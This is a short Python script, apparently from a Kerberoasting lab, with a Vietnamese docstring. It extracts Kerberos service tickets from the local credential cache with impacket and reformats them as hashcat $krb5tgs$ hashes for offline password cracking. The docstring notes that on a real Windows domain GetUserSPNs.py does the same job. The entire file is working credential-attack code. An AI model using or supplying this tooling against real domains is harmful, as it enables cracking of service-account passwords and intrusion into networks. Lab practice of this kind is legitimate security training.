"""Đổi service ticket trong credential cache (klist) sang định dạng hashcat.

Dùng:  python ve-sang-hash.py <ten_service_account> > tgs.txt

Trên domain Windows thật bạn chỉ cần GetUserSPNs.py -request. KDC của Samba từ chối
yêu cầu mà script đó gửi, nên lab này lấy vé bằng kvno rồi đổi định dạng ở đây.
"""
import os
import sys

from impacket.krb5.asn1 import Ticket
from impacket.krb5.ccache import CCache
from pyasn1.codec.der import decoder

user = sys.argv[1]
path = os.environ.get("KRB5CCNAME", f"/tmp/krb5cc_{os.getuid()}").removeprefix("FILE:")
for cred in CCache.loadFile(path).credentials:
    spn = cred["server"].prettyPrint().decode()
    if spn.startswith(("krbtgt/", "krb5_ccache_conf_data/")):
        continue
    ticket = decoder.decode(cred.ticket["data"], asn1Spec=Ticket())[0]
    etype = int(ticket["enc-part"]["etype"])
    data = ticket["enc-part"]["cipher"].asOctets()
    realm = str(ticket["realm"])
    spn = spn.split("@")[0].replace(":", "~")
    if etype == 23:
        print(f"$krb5tgs$23$*{user}${realm}${spn}*${data[:16].hex()}${data[16:].hex()}")
    else:
        print(f"$krb5tgs${etype}${user}${realm}$*{spn}*${data[-12:].hex()}${data[:-12].hex()}")
